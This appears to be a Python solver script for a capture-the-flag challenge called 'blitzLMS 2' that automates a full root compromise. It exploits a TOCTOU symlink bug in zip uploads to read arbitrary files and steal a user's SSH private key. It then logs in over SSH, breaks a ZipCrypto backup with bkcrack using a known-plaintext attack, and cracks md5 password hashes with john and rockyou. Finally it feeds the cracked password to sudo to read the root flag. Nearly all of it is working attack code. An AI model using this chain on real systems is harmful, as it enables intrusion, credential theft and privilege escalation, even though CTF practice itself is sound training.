#!/usr/bin/env python3
"""Solver for blitzLMS 2 (root flag).

Builds on the blitzLMS web foothold. The chain:

1. Use the blitzLMS arbitrary-read (TOCTOU symlink; see web/blitzlms/sol) to
   steal /home/blitz/.ssh/id_rsa, and SSH in as `blitz`.
2. Grab the world-readable backup /opt/backups/sqlite-backup-*.db.zip. It is a
   ZipCrypto-encrypted archive storing the DB *uncompressed*, so the first 16
   bytes of plaintext are the fixed SQLite header "SQLite format 3\\0".
3. bkcrack recovers the internal keys from that known plaintext and decrypts the
   archive to a SQLite DB whose `users` table holds md5 password hashes.
4. Crack blitz's md5 with john + rockyou -> the sudo password.
5. sudoers lets blitz run `/usr/bin/cat` as root (with a password), so
   `sudo cat /root/flag.txt` prints the root flag.

Requirements on the solving host: ssh, bkcrack, sqlite3, john, and a rockyou
wordlist.

Usage:
    python3 solve.py                        # local: 127.0.0.1, web 22032, ssh 22033
    python3 solve.py HOST WEB_PORT SSH_PORT
    python3 solve.py HOST WEB_PORT SSH_PORT /path/to/rockyou.txt
"""

import base64
import http.cookiejar
import io
import os
import re
import subprocess
import sys
import tempfile
import urllib.error
import urllib.request
import zipfile

HOST = sys.argv[1] if len(sys.argv) >= 4 else "127.0.0.1"
WEB_PORT = int(sys.argv[2]) if len(sys.argv) >= 4 else 22032
SSH_PORT = int(sys.argv[3]) if len(sys.argv) >= 4 else 22033
WORDLISTS = (
    [sys.argv[4]]
    if len(sys.argv) >= 5
    else [
        "/usr/share/dict/rockyou.txt",
        "/usr/share/wordlists/rockyou.txt",
        "/usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt",
    ]
)
BASE = f"http://{HOST}:{WEB_PORT}"
SQLITE_MAGIC = b"SQLite format 3\x00"
UUID_RE = re.compile(r"[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}")


# --- stage 1: the blitzLMS web arbitrary-read ---------------------------------
# Kept in sync with web/blitzlms/sol/solve.py (same TOCTOU chain). This repo's
# solvers are self-contained, so the primitive is copied rather than imported.


def build_opener():
    jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    jar.set_cookie(
        http.cookiejar.Cookie(
            0,
            "auth",
            "1",
            None,
            False,
            HOST,
            False,
            False,
            "/",
            True,
            False,
            None,
            True,
            None,
            None,
            {},
        )
    )
    return opener


def send(opener, path, data=None, headers=None):
    req = urllib.request.Request(
        BASE + path,
        data=data,
        headers=headers or {},
        method="POST" if data is not None else "GET",
    )
    try:
        return opener.open(req)
    except urllib.error.HTTPError as e:
        return e


def multipart(fields, filename, file_bytes):
    boundary = "----blitzlms"
    crlf = "\r\n"
    out = io.BytesIO()
    for key, value in fields.items():
        out.write(f"--{boundary}{crlf}".encode())
        out.write(f'Content-Disposition: form-data; name="{key}"{crlf}{crlf}'.encode())
        out.write(f"{value}{crlf}".encode())
    out.write(f"--{boundary}{crlf}".encode())
    out.write(
        f'Content-Disposition: form-data; name="file"; filename="{filename}"{crlf}'.encode()
    )
    out.write(f"Content-Type: application/zip{crlf}{crlf}".encode())
    out.write(file_bytes)
    out.write(f"{crlf}--{boundary}--{crlf}".encode())
    return out.getvalue(), {"Content-Type": f"multipart/form-data; boundary={boundary}"}


def zip_with_file(name, data):
    bio = io.BytesIO()
    with zipfile.ZipFile(bio, "w", zipfile.ZIP_STORED) as z:
        z.writestr(name, data)
    return bio.getvalue()


def zip_with_symlink(name, target):
    bio = io.BytesIO()
    with zipfile.ZipFile(bio, "w", zipfile.ZIP_STORED) as z:
        info = zipfile.ZipInfo(name)
        info.create_system = 3  # unix
        info.external_attr = 0o120777 << 16  # S_IFLNK | 0777
        z.writestr(info, target)
    return bio.getvalue()


def web_read(target):
    """Read an arbitrary file as the `blitz` web process via the TOCTOU bug."""
    opener = build_opener()
    uuid = UUID_RE.search(send(opener, "/home").read().decode()).group(0)

    upload_name, link_name = "assignment.zip", "loot"

    body, headers = multipart({}, upload_name, zip_with_file("notes.txt", b"ok"))
    send(opener, "/api/upload", body, headers)
    body, headers = multipart({"filename": upload_name}, "_", b"")
    send(opener, "/api/verify", body, headers)

    # Re-upload under the same name; the store keeps it marked verified.
    body, headers = multipart({}, upload_name, zip_with_symlink(link_name, target))
    send(opener, "/api/upload", body, headers)
    body, headers = multipart({"filename": upload_name}, "_", b"")
    send(opener, "/api/grade", body, headers)

    return send(opener, f"/assignments/{uuid}?file={link_name}").read()


# --- stage 2: SSH as blitz, crack the backup, read the root flag --------------


def ssh(key_path, command):
    return subprocess.run(
        [
            "ssh",
            "-i",
            key_path,
            "-p",
            str(SSH_PORT),
            "-o",
            "StrictHostKeyChecking=no",
            "-o",
            "UserKnownHostsFile=/dev/null",
            "-o",
            "LogLevel=ERROR",
            f"blitz@{HOST}",
            command,
        ],
        capture_output=True,
        text=True,
        timeout=60,
    ).stdout


def bkcrack_recover(workdir, zip_path, entry):
    plain = os.path.join(workdir, "plain.bin")
    with open(plain, "wb") as f:
        f.write(SQLITE_MAGIC)
    out = subprocess.run(
        ["bkcrack", "-C", zip_path, "-c", entry, "-p", plain],
        capture_output=True,
        text=True,
        timeout=600,
    ).stdout
    keys = re.search(r"Keys:\s*([0-9a-f]+)\s+([0-9a-f]+)\s+([0-9a-f]+)", out)
    if not keys:
        raise SystemExit("bkcrack did not recover keys:\n" + out)
    decrypted = os.path.join(workdir, "backup.db")
    subprocess.run(
        ["bkcrack", "-C", zip_path, "-c", entry, "-k", *keys.groups(), "-d", decrypted],
        capture_output=True,
        text=True,
        timeout=600,
    )
    return decrypted


def crack_md5(workdir, md5_hash):
    wordlist = next((w for w in WORDLISTS if os.path.exists(w)), None)
    if not wordlist:
        raise SystemExit(f"no rockyou wordlist found (tried {WORDLISTS})")
    hash_file = os.path.join(workdir, "hash.txt")
    with open(hash_file, "w") as f:
        f.write(f"blitz:{md5_hash}\n")
    subprocess.run(
        ["john", "--format=raw-md5", f"--wordlist={wordlist}", hash_file],
        capture_output=True,
        text=True,
        timeout=600,
    )
    shown = subprocess.run(
        ["john", "--show", "--format=raw-md5", hash_file],
        capture_output=True,
        text=True,
        timeout=60,
    ).stdout
    m = re.search(r"^blitz:([^:\n]+)", shown, re.MULTILINE)
    if not m:
        raise SystemExit("john did not crack the hash:\n" + shown)
    return m.group(1)


def main():
    with tempfile.TemporaryDirectory() as workdir:
        # 1. steal the SSH key through the web arbitrary-read.
        key_path = os.path.join(workdir, "id_rsa")
        raw = web_read("/home/blitz/.ssh/id_rsa").decode(errors="replace")
        key = re.search(r"-----BEGIN .+?-----END [^-]+-----", raw, re.DOTALL).group(0)
        with open(key_path, "w") as f:
            f.write(key + "\n")
        os.chmod(key_path, 0o600)

        # 2. pull the world-readable backup (one SSH round-trip).
        blob = ssh(key_path, "base64 -w0 $(ls /opt/backups/*.zip | head -1)").strip()
        zip_path = os.path.join(workdir, "backup.zip")
        with open(zip_path, "wb") as f:
            f.write(base64.b64decode(blob))
        entry = zipfile.ZipFile(zip_path).namelist()[0]

        # 3-4. bkcrack the archive, read and crack blitz's md5 hash.
        db_path = bkcrack_recover(workdir, zip_path, entry)
        md5_hash = subprocess.run(
            ["sqlite3", db_path, "SELECT password FROM users WHERE username='blitz';"],
            capture_output=True,
            text=True,
            timeout=60,
        ).stdout.strip()
        password = crack_md5(workdir, md5_hash)

        # 5. sudo cat the root flag with the cracked password.
        out = ssh(key_path, f"echo {password} | sudo -S cat /root/flag.txt 2>/dev/null")
        flag = re.search(r"CYBLTZ2026\{[^}]*\}", out)
        print(flag.group(0) if flag else out.strip())


if __name__ == "__main__":
    main()
